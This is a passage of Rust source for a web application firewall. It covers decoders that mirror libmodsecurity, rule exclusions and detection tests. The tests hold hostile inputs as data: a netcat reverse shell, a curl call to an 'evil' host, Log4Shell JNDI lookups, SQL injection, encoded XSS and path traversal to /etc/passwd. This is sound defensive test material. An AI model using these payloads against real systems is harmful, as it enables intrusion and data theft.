        if b[i] != b'\\' || i + 1 >= b.len() {
            out.push(b[i]);
            i += 1;
            continue;
        }

        let c = b[i + 1];

        if c | 0x20 == b'u'
            && i + 6 <= b.len()
            && let Some(code) = hex_value(&b[i + 2..i + 6])
        {
            out.push(fold_wide(code));
            i += 6;
            continue;
        }

        if c | 0x20 == b'x'
            && i + 4 <= b.len()
            && let Some(code) = hex_value(&b[i + 2..i + 4])
        {
            out.push(code as u8);
            i += 4;
            continue;
        }

        if (b'0'..=b'7').contains(&c) {
            let mut value: u32 = 0;
            let mut used = 0;
            while used < 3
                && i + 1 + used < b.len()
                && (b'0'..=b'7').contains(&b[i + 1 + used])
            {
                value = value * 8 + (b[i + 1 + used] - b'0') as u32;
                used += 1;
            }
            out.push((value & 0xFF) as u8);
            i += 1 + used;
            continue;
        }

        // The named escapes, then the rule libmodsecurity applies to every
        // other character: drop the backslash and keep it. That is the whole
        // point for a rule looking for a tag — `\<script\>` is `<script>`.
        out.push(match c {
            b'a' => 0x07,
            b'b' => 0x08,
            b'f' => 0x0C,
            b'n' => 0x0A,
            b'r' => 0x0D,
            b't' => 0x09,
            b'v' => 0x0B,
            other => other,
        });
        i += 2;
    }

    String::from_utf8_lossy(&out).into_owned()
}

/// `cssDecode`: the backslash-hex escape CSS allows, `\3c` for `<`.
pub(crate) fn css_decode(s: &str) -> String {
    if !s.contains('\\') {
        return s.to_string();
    }

    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;

    while i < b.len() {
        if b[i] != b'\\' || i + 1 >= b.len() {
            out.push(b[i]);
            i += 1;
            continue;
        }

        let c = b[i + 1];

        // A backslash before a newline is a line continuation: both go, and
        // so does the second half of a CRLF pair.
        if c == b'\n' || c == b'\r' {
            i += 2;
            if i < b.len() && (b[i] == b'\n' || b[i] == b'\r') && b[i] != c {
                i += 1;
            }
            continue;
        }

        if c.is_ascii_hexdigit() {
            // Up to six digits, of which only the low byte survives — the same
            // truncation as an HTML entity, so `\00003c` is `<`.
            let mut value: u32 = 0;
            let mut used = 0;
            while used < 6
                && i + 1 + used < b.len()
                && b[i + 1 + used].is_ascii_hexdigit()
            {
                value = value * 16 + (b[i + 1 + used] as char).to_digit(16).unwrap_or(0);
                used += 1;
            }
            out.push((value & 0xFF) as u8);
            i += 1 + used;

            // CSS lets one whitespace character end an escape, and it belongs
            // to the escape rather than to the text: `\3c script` is
            // `<script`, which is exactly what the rule is looking for.
            if i < b.len() && matches!(b[i], b' ' | b'\t' | b'\n' | b'\r' | 0x0C) {
                i += 1;
            }
            continue;
        }

        out.push(c);
        i += 2;
    }

    String::from_utf8_lossy(&out).into_owned()
}

/// `removeNulls`: a NUL byte inside a payload splits it for a rule while the
/// application behind reads straight past it.
pub(crate) fn remove_nulls(s: &str) -> String {
    if !s.contains('\0') {
        return s.to_string();
    }
    s.chars().filter(|c| *c != '\0').collect()
}

// ─── decide ──────────────────────────────────────────────

/// Map a decision Level to a ModuleDecision, applying the rule_engine mode.
/// In DetectionOnly mode nothing is enforced — every decision becomes an Alert.
fn decide(
    policy: &PolicyInfo,
    level: Level,
    reason: String,
    findings: Findings,
) -> ModuleDecision {
    // DetectionOnly still reports what matched. Seeing which rules would have
    // fired is the entire point of running a policy in that mode, so what
    // would have happened is recorded on the findings for the traffic record
    // to say.
    // A refusal by the rules is what Smart Protect counts — made, or one this
    // policy would have made while only watching. A challenge is not.
    let mut findings = findings;
    findings.offence = matches!(level, Level::Block);

    if policy.rule_engine == "DetectionOnly" {
        findings.detection = Some(match level {
            Level::Block     => Detection::WouldBlock,
            Level::Challenge => Detection::WouldChallenge,
        });
        return ModuleDecision::Alert { reason, findings };
    }
    match level {
        Level::Challenge => ModuleDecision::Challenge { reason, findings },
        Level::Block     => {
            ModuleDecision::Drop { reason, status: StatusCode::FORBIDDEN, findings }
        }
    }
}

// ─── DB helpers ──────────────────────────────────────────

/// Fetch the WAF policy assigned to a site.
/// Returns None if the site has no policy (waf_policy_id IS NULL).
async fn get_site_policy(db: &SqlitePool, site_id: i64) -> Option<PolicyInfo> {
    sqlx::query!(
        "SELECT p.id                  as \"id!\",
                p.rule_engine,
                p.score_threshold     as \"score_threshold!\",
                p.challenge_threshold as \"challenge_threshold!\"
         FROM   policies p
         JOIN   sites    s ON s.waf_policy_id = p.id
         WHERE  s.id = ?",
        site_id
    )
    .fetch_optional(db)
    .await
    .ok()
    .flatten()
    .map(|r| PolicyInfo {
        id:                  r.id,
        rule_engine:         r.rule_engine,
        score_threshold:     r.score_threshold,
        challenge_threshold: r.challenge_threshold,
    })
}

/// Fetch all enabled rules for a policy, ordered by id.
/// One rule a site does not apply, and where and for whom it does not apply.
struct Exclusion {
    external_id: Option<i64>,
    rule_id:     Option<i64>,
    path_prefix: String,
    /// The clients this covers. `None` is every client. A block that fails to
    /// parse is treated as matching nobody — see `get_exclusions`.
    client:      Option<crate::forwarded::Cidr>,
}

impl Exclusion {
    /// Does this exclusion silence `rule` on `path` for `client`?
    ///
    /// A catalogue rule is matched by its number, not by its row id, so an
    /// exclusion survives the set being removed and installed again — which
    /// rewrites every row with a new id.
    fn silences(&self, rule: &RuleRow, path: &str, client: std::net::IpAddr) -> bool {
        let same_rule = match (self.external_id, self.rule_id) {
            (Some(ext), _) => rule.external_id == Some(ext),
            (_, Some(id))  => rule.id == id,
            // The CHECK constraint makes this unreachable from the database.
            // Treated as matching nothing rather than everything: a row we
            // cannot read is not grounds for turning a rule off.
            _ => false,
        };
        if !same_rule {
            return false;
        }
        if !under_prefix(path, &self.path_prefix) {
            return false;
        }
        // An exclusion with no block covers every client. One with a block
        // covers only what it names, so the rule keeps protecting the site
        // from everyone else — which is the point of narrowing by client.
        match self.client {
            Some(cidr) => cidr.contains(client),
            None       => true,
        }
    }
}

/// Whether `path` is the prefix or below it, a whole segment at a time: `/dav`
/// covers `/dav` and `/dav/files`, not `/davx`. An empty prefix covers every
/// path. By segment, because nobody writing `/files` means `/filesystem`.
pub(crate) fn under_prefix(path: &str, prefix: &str) -> bool {
    if prefix.is_empty() {
        return true;
    }
    match path.strip_prefix(prefix) {
        Some(rest) => prefix.ends_with('/') || rest.is_empty() || rest.starts_with('/'),
        None       => false,
    }
}

/// A request path as the upstream will receive it: `.` and `..` segments
/// resolved, and their percent-encoded forms with them.
///
/// The upstream request is built by parsing a URL, and parsing resolves dot
/// segments, so `/files/../admin` reaches the backend as `/admin`. Matching an
/// exclusion against the path as typed would count that request as under
/// `/files` and switch the rule off for an attack on `/admin`. The rules
/// themselves still see the raw path: the `../` in it is exactly what the
/// traversal rules look for.
pub(crate) fn path_as_forwarded(path: &str) -> String {
    match url::Url::parse(&format!("http://upstream{path}")) {
        Ok(u)  => u.path().to_string(),
        Err(_) => path.to_string(),
    }
}

/// Exclusions recorded for a policy.
///
/// Per policy, like every other decision about what a request meets. Sites
/// that face different things are given different policies, so a
/// policy is already the group an exclusion is decided for; a path prefix or a
/// client block narrows it further where one application needs that.
async fn get_exclusions(db: &SqlitePool, policy_id: i64) -> Vec<Exclusion> {
    sqlx::query!(
        "SELECT external_id, rule_id, path_prefix as \"path_prefix!\", client_cidr
         FROM   policy_rule_exclusions
         WHERE  policy_id = ?",
        policy_id
    )
    .fetch_all(db)
    .await
    .unwrap_or_default()
    .into_iter()
    .filter_map(|r| {
        // A stored block that no longer parses would otherwise widen the
        // exclusion to every client — turning a narrow tuning into a hole
        // silently. The row is dropped and said aloud instead.
        let client = match r.client_cidr.as_deref() {
            None | Some("") => None,
            Some(raw) => match crate::forwarded::Cidr::parse(raw) {
                Some(c) => Some(c),
                None => {
                    tracing::warn!(
                        cidr = raw,
                        "Ignoring a rule exclusion whose client block cannot be parsed"
                    );
                    return None;
                }
            },
        };
        Some(Exclusion {
            external_id: r.external_id,
            rule_id:     r.rule_id,
            path_prefix: r.path_prefix,
            client,
        })
    })
    .collect()
}

/// A condition's zone and decodings as the engine runs them. No targets for
/// one naming either a zone or a decoding this version does not know, which
/// is never run.
fn runnable(id: i64, name: &str, zone: &str, transforms: &[String]) -> (Option<Vec<Target>>, Vec<Transform>) {
    let Some(targets) = parse_zone(zone) else {
        tracing::warn!(rule_id = id, rule = %name, zone = %zone,
                       "WAF rule reads a zone this version does not, and is not run");
        return (None, Vec::new());
    };
    match parse_list(transforms) {
        Ok(chain) => (Some(targets), chain),
        Err(unknown) => {
            tracing::warn!(rule_id = id, rule = %name, transform = %unknown,
                           "WAF rule names a decoding this version does not apply, and is not run");
            (None, Vec::new())
        }
    }
}

/// A pattern with the policy's lists in it. No targets for one naming a list
/// this version does not know, which is never run.
fn with_values(id: i64, name: &str, targets: Option<Vec<Target>>, pattern: &str,
               values: &std::collections::HashMap<String, String>) -> (Option<Vec<Target>>, String) {
    match crate::modules::values::substitute(pattern, values) {
        Ok(p) => (targets, p),
        Err(list) => {
            tracing::warn!(rule_id = id, rule = %name, list = %list,
                           "WAF rule reads a list this version does not know, and is not run");
            (None, pattern.to_string())
        }
    }
}

async fn get_rules(db: &SqlitePool, policy_id: i64) -> Vec<RuleRow> {
    let rows = sqlx::query!(
        "SELECT id       as \"id!\",
                external_id,
                name,
                zone,
                pattern,
                score    as \"score!\",
                action,
                negate   as \"negate!: bool\",
                conditions as \"conditions!\",
                transforms as \"transforms!\"
         FROM   waf_rules
         WHERE  policy_id = ? AND enabled = 1
         ORDER  BY id",
        policy_id
    )
    .fetch_all(db)
    .await
    .unwrap_or_default();
    let values = crate::modules::values::of_policy(db, policy_id).await;

    rows.into_iter()
        .map(|r| {
            // Once per change to the configuration, which is when this is
            // read: a zone or a decoding this version does not know is not
            // run, and said so, rather than read as everything or as nothing.
            let (targets, chain) = runnable(r.id, &r.name, &r.zone, &transforms_from_column(&r.transforms));
            let (targets, pattern) = with_values(r.id, &r.name, targets, &r.pattern, &values);
            let and: Vec<RuleCondition> = match read_conditions(&r.conditions) {
                Some(list) => list.into_iter().map(|c| {
                    let (targets, chain) = runnable(r.id, &r.name, &c.zone, &c.transforms);
                    let (targets, pattern) = with_values(r.id, &r.name, targets, &c.pattern, &values);
                    RuleCondition { targets, pattern, negate: c.negate, chain }
                }).collect(),
                None => {
                    tracing::warn!(rule_id = r.id, rule = %r.name,
                                   "WAF rule's conditions cannot be read, and it is not run");
                    // One that never holds, so the rule does not run on its
                    // first condition alone.
                    vec![RuleCondition { targets: None, pattern: String::new(), negate: false, chain: Vec::new() }]
                }
            };
            RuleRow {
                id:          r.id,
                external_id: r.external_id,
                name:        r.name,
                zone:        r.zone,
                targets,
                pattern,
                negate:      r.negate,
                chain,
                and,
                score:       r.score,
                action:      r.action,
            }
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::{Exclusion, RuleRow};
    use regex::Regex;

    /// A rule anchored to the path root has to be shown the path as a backend
    /// reads it, or writing the path another way walks past it.
    #[test]
    fn a_path_written_another_way_is_also_read_the_way_a_backend_reads_it() {
        use super::normalised_paths;
        for written in ["//.env", "/a/b/../../.env", "/./.env", "///.env", "/a//../.env",
                        "/a/%2e%2e/.env", "/%2e/.env", "/a/..%2f.env", "\\.env"] {
            assert!(normalised_paths(written).iter().any(|p| p == "/.env"),
                    "{written:?} was not read as /.env: {:?}", normalised_paths(written));
        }
        // An ordinary path is already what a backend reads: nothing is added,
        // so ordinary traffic is matched once.
        for plain in ["/", "/index.php", "/a/b/c.html", "/caf%C3%A9/menu", "/files/a%20b.txt", "/.env"] {
            assert!(normalised_paths(plain).is_empty(), "{plain:?} gained {:?}", normalised_paths(plain));
        }
    }

    #[test]
    fn the_env_rule_sees_through_a_path_written_to_avoid_it() {
        let re = Regex::new(&pattern("930-lfi.rules.toml", 930011)).unwrap();
        for written in ["//.env", "/a/b/../../.env", "/x/y/z/../../../.env"] {
            assert!(!re.is_match(written), "{written:?} needs no help — pick a harder case");
            assert!(super::normalised_paths(written).iter().any(|p| re.is_match(p)), "{written:?} got past");
        }
    }

    fn gzip(data: &[u8]) -> Vec<u8> {
        use std::io::Write;
        let mut e = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
        e.write_all(data).unwrap();
        e.finish().unwrap()
    }

    fn encoded_as(encoding: &str) -> axum::http::HeaderMap {
        let mut h = axum::http::HeaderMap::new();
        h.insert(axum::http::header::CONTENT_ENCODING, encoding.parse().unwrap());
        h
    }

    #[test]
    fn a_compressed_body_is_read_as_what_it_holds() {
        use super::inflated;
        use std::io::Write;
        let payload = b"q=1 union select password from users";

        assert_eq!(inflated(&encoded_as("gzip"), &gzip(payload)).as_deref(), Some(&payload[..]));
        assert_eq!(inflated(&encoded_as("GZIP"), &gzip(payload)).as_deref(), Some(&payload[..]));

        // deflate, as the standard has it and as clients send it.
        let mut z = flate2::write::ZlibEncoder::new(Vec::new(), flate2::Compression::default());
        z.write_all(payload).unwrap();
        assert_eq!(inflated(&encoded_as("deflate"), &z.finish().unwrap()).as_deref(), Some(&payload[..]));
        let mut d = flate2::write::DeflateEncoder::new(Vec::new(), flate2::Compression::default());
        d.write_all(payload).unwrap();
        assert_eq!(inflated(&encoded_as("deflate"), &d.finish().unwrap()).as_deref(), Some(&payload[..]));

        // Not compressed, or not in a way this reads: matched as it arrived.
        assert_eq!(inflated(&axum::http::HeaderMap::new(), payload), None);
        assert_eq!(inflated(&encoded_as("br"), payload), None);
        assert_eq!(inflated(&encoded_as("gzip"), b"this is not gzip"), None);
    }

    /// Only the start of a body is in hand, so the compressed stream ends
    /// early. What it held up to there is still read.
    #[test]
    fn a_compressed_body_cut_short_is_read_as_far_as_it_goes() {
        let mut payload = b"cmd=xp_cmdshell&pad=".to_vec();
        payload.extend(std::iter::repeat_n(b"0123456789abcdef".iter().copied(), 4000).flatten());
        let whole = gzip(&payload);
        let start = &whole[..whole.len() / 2];
        let read = super::inflated(&encoded_as("gzip"), start).expect("nothing was read of a truncated body");
        assert!(read.starts_with(b"cmd=xp_cmdshell"));
    }

    /// A body made to expand without end costs no more than any other.
    #[test]
    fn a_compressed_body_is_inflated_only_as_far_as_bodies_are_inspected() {
        let bomb = gzip(&vec![b'a'; 64 * 1024 * 1024]);
        let read = super::inflated(&encoded_as("gzip"), &bomb).unwrap();
        assert_eq!(read.len() as u64, super::inflate_limit());
    }

    /// Pull one rule's pattern out of the shipped catalog, so the test checks
    /// what actually loads rather than a copy that can drift from it.
    fn pattern(file: &str, id: u32) -> String {
        let text = std::fs::read_to_string(format!("rules/{file}"))
            .unwrap_or_else(|e| panic!("rules/{file}: {e}"));
        for block in text.split("[[rules]]").skip(1) {
            if !block.contains(&format!("id          = {id}")) {
                continue;
            }
            for line in block.lines() {
                if let Some(rest) = line.trim().strip_prefix("pattern     = ") {
                    return rest.trim().trim_matches('\'').to_string();
                }
            }
        }
        panic!("rule {id} not found in rules/{file}");
    }

    #[test]
    fn command_chaining_ignores_names_that_merely_start_with_a_command() {
        let re = Regex::new(&pattern("932-rce.rules.toml", 932012)).unwrap();

        // A Cookie header is semicolon-separated by definition, so these are
        // ordinary traffic. "nc" matching the "nc" of "nc_token" scored 8 of a
        // threshold of 10 on every request an application like Nextcloud made.
        for benign in [
            "oc_sessionPassphrase=abc; nc_token=xyz",
            "a=1; nc_username=yariv",
            "session=1; identity=bob",
            "x=1; catalogue=shoes",
            "x=1; lsp_id=42",
            "x=1; shop_cart=3",
        ] {
            assert!(!re.is_match(benign), "false positive on {benign:?}");
        }
    }

    #[test]
    fn command_chaining_still_catches_the_real_thing() {
        let re = Regex::new(&pattern("932-rce.rules.toml", 932012)).unwrap();
        for attack in [
            "; nc -e /bin/sh 10.0.0.1",
            "; ls -la",
            "| cat /etc/passwd",
            "; whoami",
            "`id`",
            ";curl http://evil/x",
            "; netcat 10.0.0.1 4444",
        ] {
            assert!(re.is_match(attack), "missed {attack:?}");
        }
    }

    #[test]
    fn double_encoding_means_an_encoded_percent_not_two_escapes() {
        let re = Regex::new(&pattern("920-protocol.rules.toml", 920002)).unwrap();

        // Two escapes in a row is ordinary URL encoding, not an attack. Any
        // character outside ASCII produces several, so matching them would
        // score every request carrying a non-English filename.
        for benign in [
            "requesttoken=abc%3D%3Adef%3D",
            "/files/%D7%AA%D7%9E%D7%95%D7%A0%D7%94.jpg",
            "/files/caf%C3%A9.txt",
            "/files/%F0%9F%93%81.png",
            "/x?q=hello%20%22world%22",
        ] {
            assert!(!re.is_match(benign), "false positive on {benign:?}");
        }

        // A percent that has itself been encoded is the real thing.
        for attack in ["%253Cscript%253E", "%252e%252e%252f", "%%3C"] {
            assert!(re.is_match(attack), "missed {attack:?}");
        }
    }

    #[test]
    fn one_invalid_escape_does_not_switch_decoding_off() {
        // A single escape that does not decode to UTF-8 must not leave the
        // whole field in its raw, still-encoded form: every rule needing the
        // decoded text would miss the attack beside it, while the backend
        // decodes the rest and receives it. A junk extra parameter is enough
        // to try.
        for (field, decoded) in [
            ("%45VILBODY%FF",                          "EVILBODY"),
            ("x=%45VILBODY&y=%C0",                     "EVILBODY"),
            ("%3Cscript%3Ealert(1)%3C%2Fscript%3E%E9", "<script>alert(1)</script>"),
            ("%FF%27%20OR%201%3D1--",                  "' OR 1=1--"),
        ] {
            let forms = super::zone_text(field, true);
            assert!(forms.iter().any(|f| f.contains(decoded)),
                    "{field:?} never decoded to {decoded:?}: {forms:?}");
        }
    }

    #[test]
    fn shipped_rules_see_through_a_stray_invalid_escape() {
        // The same bypass against two instant-block rules from the bundled
        // sets, rather than a pattern written for the test: a junk parameter
        // carrying one byte that is not UTF-8 hid each attack from its rule.
        for (file, id, field) in [
            ("942-sqli.rules.toml", 942016, "q=%78p_cmdshell&z=%FF"),
            ("942-sqli.rules.toml", 942006, "q=drop%20table%20users&z=%C0"),
        ] {
            let re = Regex::new(&pattern(file, id)).unwrap();
            let forms = super::zone_text(field, true);
            assert!(forms.iter().any(|f| re.is_match(f)),
                    "rule {id} missed {field:?}; forms were {forms:?}");
        }
    }

    #[test]
    fn valid_encoding_decodes_exactly_as_before() {
        // The fix changes only what happens to invalid bytes.
        assert_eq!(super::percent_decode("caf%C3%A9"), "café");
        assert_eq!(super::percent_decode("a%20b%2Fc"), "a b/c");
        assert_eq!(super::percent_decode("plain"), "plain");
        assert_eq!(super::percent_decode("%2545"), "%45", "one level per call, as before");
        assert_eq!(super::percent_decode("100%"), "100%", "a stray percent is left alone");
    }

    #[test]
    fn html_entities_decode_the_way_libmodsecurity_does() {
        let d = super::html_entity_decode;
        assert_eq!(d("&lt;script&gt;"),      "<script>");
        assert_eq!(d("&#60;script&#62;"),    "<script>");
        assert_eq!(d("&#x3c;script&#X3E;"),  "<script>");
        assert_eq!(d("&quot;"),              "\"");

        // The semicolon is optional, to libmodsecurity as to a browser.
        assert_eq!(d("&lt&gt"),   "<>");
        assert_eq!(d("&#60&#62"), "<>");

        // Only five names are recognised, so everything else is text — and an
        // '&' between query parameters must come through untouched, or every
        // ordinary request would grow a second, wrong form.
        assert_eq!(d("&dollar;&lbrace;"), "&dollar;&lbrace;");
        assert_eq!(d("a=1&b=2"),          "a=1&b=2");
        assert_eq!(d("plain"),            "plain");
        assert!(!d("x&nbsp;y").contains("nbsp"), "a named entity was left whole");

        // Truncated to one byte, quirk included: a rule written against
        // libmodsecurity expects `&#256;` to be a NUL, not 'Ā'.
        assert_eq!(d("&#256;"), "\u{0}");
    }

    #[test]
    fn javascript_escapes_decode_the_way_libmodsecurity_does() {
        let d = super::js_decode;
        assert_eq!(d(r"\x3cscript\x3e"),   "<script>");
        assert_eq!(d(r"\u003cscript\u003e"), "<script>");
        assert_eq!(d(r"\74script\76"),     "<script>", "octal");
        assert_eq!(d(r"\n\t"),             "\n\t");

        // The full-width block folds onto ASCII, which is the whole reason
        // this matters: `\uff1c` is the '<' the XSS rules are looking for.
        // Only the escape is folded — a literal '＜' in the text is left alone,
        // as libmodsecurity leaves it.
        assert_eq!(d(r"\uff1cscript\uff1e"), "<script>");

        // An escape with no meaning keeps the character and loses the
        // backslash, so `\<script\>` reaches a rule as a tag.
        assert_eq!(d(r"\<script\>"), "<script>");

        assert_eq!(d("no escapes here"), "no escapes here");
        assert_eq!(d(r"trailing\"),      r"trailing\", "a lone backslash is text");
    }

    #[test]
    fn css_escapes_decode_the_way_libmodsecurity_does() {
        let d = super::css_decode;
        assert_eq!(d(r"\3c script"),    "<script", "one space ends the escape");
        assert_eq!(d(r"\00003cscript"), "<script", "six digits, low byte kept");
        assert_eq!(d("\\\n<script"),    "<script", "a line continuation is removed");
        assert_eq!(d(r"\<script"),      "<script");
        assert_eq!(d("nothing to do"),  "nothing to do");
    }

    #[test]
    fn percent_u_escapes_decode() {
        let d = super::url_decode_uni;
        assert_eq!(d("%u003cscript%u003e"), "<script>");
        assert_eq!(d("%uff1cscript"),       "<script", "full-width folds to ASCII");
        assert_eq!(d("%3Cscript%3E"),       "<script>", "ordinary escapes still decode");
        assert_eq!(d("100%"),               "100%");
        assert_eq!(d("%zz"),                "%zz");
    }

    #[test]
    fn shipped_rules_see_through_the_escapes_crs_declares() {
        // The XSS rules are written against text that has been through
        // htmlEntityDecode, jsDecode and cssDecode. Without those decodes each
        // of these would reach the rule as the escape text it is, and match
        // nothing.
        let re = Regex::new(&pattern("941-xss.rules.toml", 941001)).unwrap();
        for field in [
            "q=&#60;script&#62;alert(1)",
            "q=&lt;script&gt;alert(1)",
            "q=&#x3c;script&#x3e;alert(1)",
            r"q=\x3cscript\x3ealert(1)",
            r"q=\u003cscript\u003ealert(1)",
            r"q=\uff1cscript\uff1ealert(1)",
            r"q=\<script\>alert(1)",
            "q=%u003cscript%u003e",
            // The entity itself percent-encoded, which is how it arrives from
            // a browser: the chain starts by undoing that.
            "q=%26lt%3Bscript%26gt%3B",
        ] {
            let forms = super::zone_text(field, true);
            assert!(forms.iter().any(|f| re.is_match(f)),
                    "rule 941001 missed {field:?}; forms were {forms:?}");
        }
    }

    #[test]
    fn log4shell_survives_the_escapes_it_hides_behind() {
        // CRS 944150 declares t:jsDecode,t:htmlEntityDecode, which is why the
        // converter refuses it and sets/1030-java says Log4Shell is not
        // covered. These are the forms it is written to see through.
        for field in [
            r"x=\u0024\u007bjndi:ldap://evil/a\u007d",
            "x=&#36;&#123;jndi:ldap://evil/a&#125;",
            "x=%24%7bjndi:ldap://evil/a%7d",
        ] {
            let forms = super::zone_text(field, true);
            assert!(forms.iter().any(|f| f.contains("${jndi:ldap://")),
                    "{field:?} never reduced to the payload: {forms:?}");
        }
    }

    #[test]
    fn a_path_written_to_be_read_around_is_read_normalised() {
        use super::normalize_path_win as n;
        assert_eq!(n("/etc/./passwd"), "/etc/passwd");
        assert_eq!(n("/etc//passwd"), "/etc/passwd");
        assert_eq!(n("/var/www/../../etc/passwd"), "/etc/passwd");
        assert_eq!(n("..\\..\\windows\\win.ini"), "../../windows/win.ini");
        assert_eq!(n("../../etc/passwd"), "../../etc/passwd");
        assert_eq!(n("/../../etc/passwd"), "/etc/passwd");
        assert_eq!(n("c:\\boot.ini"), "c:/boot.ini");
        assert_eq!(n("/a/b/"), "/a/b/");
        // One argument's value, as CRS normalises it, and the same inside a
        // whole query string, where the name before it is a segment too.
        let forms = super::zone_text("..%5c..%5cwindows%5c.%5cwin.ini", true);
        assert!(forms.iter().any(|f| f == "../../windows/win.ini"), "{forms:?}");
        let forms = super::zone_text("file=..%5c..%5cwindows%5c.%5cwin.ini", true);
        assert!(forms.iter().any(|f| f.ends_with("windows/win.ini")), "{forms:?}");
        let forms = super::zone_text("f=/etc/./passwd", true);
        assert!(forms.iter().any(|f| f == "f=/etc/passwd"), "{forms:?}");
    }

    #[test]
    fn ordinary_text_still_costs_one_form() {
        // The decoders run on every request, so text they cannot change must
        // not produce a second copy of itself for every rule to be matched
        // against twice.
        assert_eq!(super::zone_text("q=red running shoes", true).len(), 1);
        assert_eq!(super::zone_text("a=1&b=2", true), vec!["a=1&b=2".to_string()],
                   "an ampersand between parameters is not an entity");
        assert_eq!(super::zone_text("/static/app.js", false).len(), 1);
    }

    #[test]
    fn admin_probing_is_anchored_to_the_path_root() {
        let re = Regex::new(&pattern("913-scanners.rules.toml", 913015)).unwrap();

        // An application's own settings page is not someone probing for one.
        // Unanchored, Nextcloud's /index.php/settings/admin scored 4 every time
        // an administrator opened it.
        for benign in [
            "/index.php/settings/admin",
            "/index.php/settings/admin/overview",
            "/settings/admin/serverinfo",
            "/apps/admin_audit/js/x.js",
            "/index.php/apps/theming/manager",
        ] {
            assert!(!re.is_match(benign), "false positive on {benign:?}");
        }

        for probe in [
            "/admin", "/admin/", "/admin?x=1", "/wp-admin/install.php",
            "/phpmyadmin/", "/manager/html", "/actuator/env",
            "/phpinfo.php", "/server-status", "/web.config",
        ] {
            assert!(re.is_match(probe), "missed {probe:?}");
        }

        // .env left this rule for 930011, which blocks it. Matched in both, a
        // request for one scored 4 here and 7 there: 11 from two rules reading
        // the same six characters.
        assert!(!re.is_match("/.env"), "913015 should no longer match .env");
        let env = Regex::new(&pattern("930-lfi.rules.toml", 930011)).unwrap();
        for probe in ["/.env", "/laravel/.env", "/.env.production", "/wp-config.php"] {
            assert!(env.is_match(probe), "930011 missed {probe:?}");
        }

        // .git left this rule for 913016, which blocks rather than scores. One
        // request attributed to two rules for the same reason is harder to read
        // than either alone, so it must not be matched in both places.
        assert!(!re.is_match("/.git/config"), "913015 should no longer match .git");

        let git = Regex::new(&pattern("913-scanners.rules.toml", 913016)).unwrap();
        for probe in ["/.git", "/.git/", "/.git/config", "/app/.git/HEAD"] {
            assert!(git.is_match(probe), "913016 missed {probe:?}");
        }
        // Narrower than the rule it came from, because it blocks: a repository
        // served over HTTP and a file merely named .gitignore are not the same
        // thing.
        for benign in ["/.gitignore", "/.gitattributes", "/myrepo.git/info/refs"] {
            assert!(!git.is_match(benign), "913016 false positive on {benign:?}");
        }
    }

    #[test]
    fn the_sql_comment_rule_ignores_a_mime_wildcard() {
        let re = Regex::new(&pattern("942-sqli.rules.toml", 942007)).unwrap();
        // Every HTTP client sends this by default.
        assert!(!re.is_match("*/*"));
        assert!(!re.is_match("text/html, */*;q=0.8"));
        // Still catches comments used to truncate a query.
        assert!(re.is_match("' OR 1=1 --"));
        assert!(re.is_match("UNION/**/SELECT"));
    }

    #[test]
    fn union_select_is_matched_as_words_not_inside_them() {
        // 942001 blocks on its own since owasp-sqli v3, so the English it used
        // to match inside other words would now be refused.
        let re = Regex::new(&pattern("942-sqli.rules.toml", 942001)).unwrap();
        for attack in [
            "1 UNION SELECT 1",
            "1UNION SELECT 1",
            "x)UNION/**/SELECT 1",
            "' union all select null--",
            "-1 UnIoN/**/AlL/**/SeLeCt 1,2",
            "')union select(1)",
        ] {
            assert!(re.is_match(attack), "942001 missed {attack:?}");
        }
        for prose in [
            "the union selected a new chair",
            "reunion selection",
            "Union Selectmen",
            "communion selections",
        ] {
            assert!(!re.is_match(prose), "942001 false positive on {prose:?}");
        }
    }

    // ── Exclusions ───────────────────────────────────────

    /// A rule as the engine holds it, for the matching tests below.
    fn rule(id: i64, external_id: Option<i64>) -> RuleRow {
        RuleRow {
            id,
            external_id,
            name:    "test".into(),
            zone:    "URL".into(),
            targets: Some(vec![crate::modules::targets::Target::Url]),
            pattern: ".".into(),
            negate:  false,
            chain:   Vec::new(),
            and:     Vec::new(),
            score:   5,
            action:  "score".into(),
        }
    }

    fn by_number(external_id: i64, prefix: &str) -> Exclusion {
        Exclusion {
            external_id: Some(external_id),
            rule_id: None,
            path_prefix: prefix.into(),
            client: None,
        }
    }

    fn ip(s: &str) -> std::net::IpAddr { s.parse().expect("a literal address") }

    fn for_client(external_id: i64, cidr: &str) -> Exclusion {
        Exclusion {
            external_id: Some(external_id),
            rule_id: None,
            path_prefix: String::new(),
            client: crate::forwarded::Cidr::parse(cidr),
        }
    }

    #[test]
    fn an_exclusion_silences_only_the_rule_it_names() {
        let ex = by_number(913015, "");
        assert!( ex.silences(&rule(1, Some(913015)), "/anything", ip("203.0.113.9")));
        assert!(!ex.silences(&rule(2, Some(913016)), "/anything", ip("203.0.113.9")));
        assert!(!ex.silences(&rule(3, None),         "/anything", ip("203.0.113.9")));
    }

    #[test]
    fn an_empty_prefix_means_the_whole_site() {
        let ex = by_number(913015, "");
        for path in ["/", "/admin", "/deep/nested/path"] {
            assert!(ex.silences(&rule(1, Some(913015)), path, ip("203.0.113.9")), "{path} should be covered");
        }
    }

    #[test]
    fn a_prefix_confines_the_exclusion_to_that_path() {
        let ex = by_number(913015, "/remote.php/dav/");
        assert!( ex.silences(&rule(1, Some(913015)), "/remote.php/dav/files/yariv/x", ip("203.0.113.9")));
        // The rule still runs everywhere else on the site, which is the whole
        // reason for having a prefix at all.
        assert!(!ex.silences(&rule(1, Some(913015)), "/admin", ip("203.0.113.9")));
        assert!(!ex.silences(&rule(1, Some(913015)), "/remote.php/other", ip("203.0.113.9")));
    }

    #[test]
    fn a_catalogue_rule_is_matched_by_number_not_by_row_id() {
        // Removing a set and installing it again rewrites every row with a new
        // id. The exclusion has to survive that, or it stops applying at the
        // moment the rule comes back — silently, and only in production.
        let ex = by_number(913015, "");
        assert!(ex.silences(&rule(7,   Some(913015)), "/x", ip("203.0.113.9")), "before a reinstall");
        assert!(ex.silences(&rule(914, Some(913015)), "/x", ip("203.0.113.9")), "after a reinstall");
    }

    #[test]
    fn a_custom_rule_is_matched_by_row_id_because_it_has_no_number() {
        let ex = Exclusion { external_id: None, rule_id: Some(42), path_prefix: "".into(), client: None };
        assert!( ex.silences(&rule(42, None), "/x", ip("203.0.113.9")));
        assert!(!ex.silences(&rule(43, None), "/x", ip("203.0.113.9")));
        // A row id must never reach across to a catalogue rule that happens to
        // sit at the same id.
        assert!(!ex.silences(&rule(43, Some(42)), "/x", ip("203.0.113.9")));
    }

    #[test]
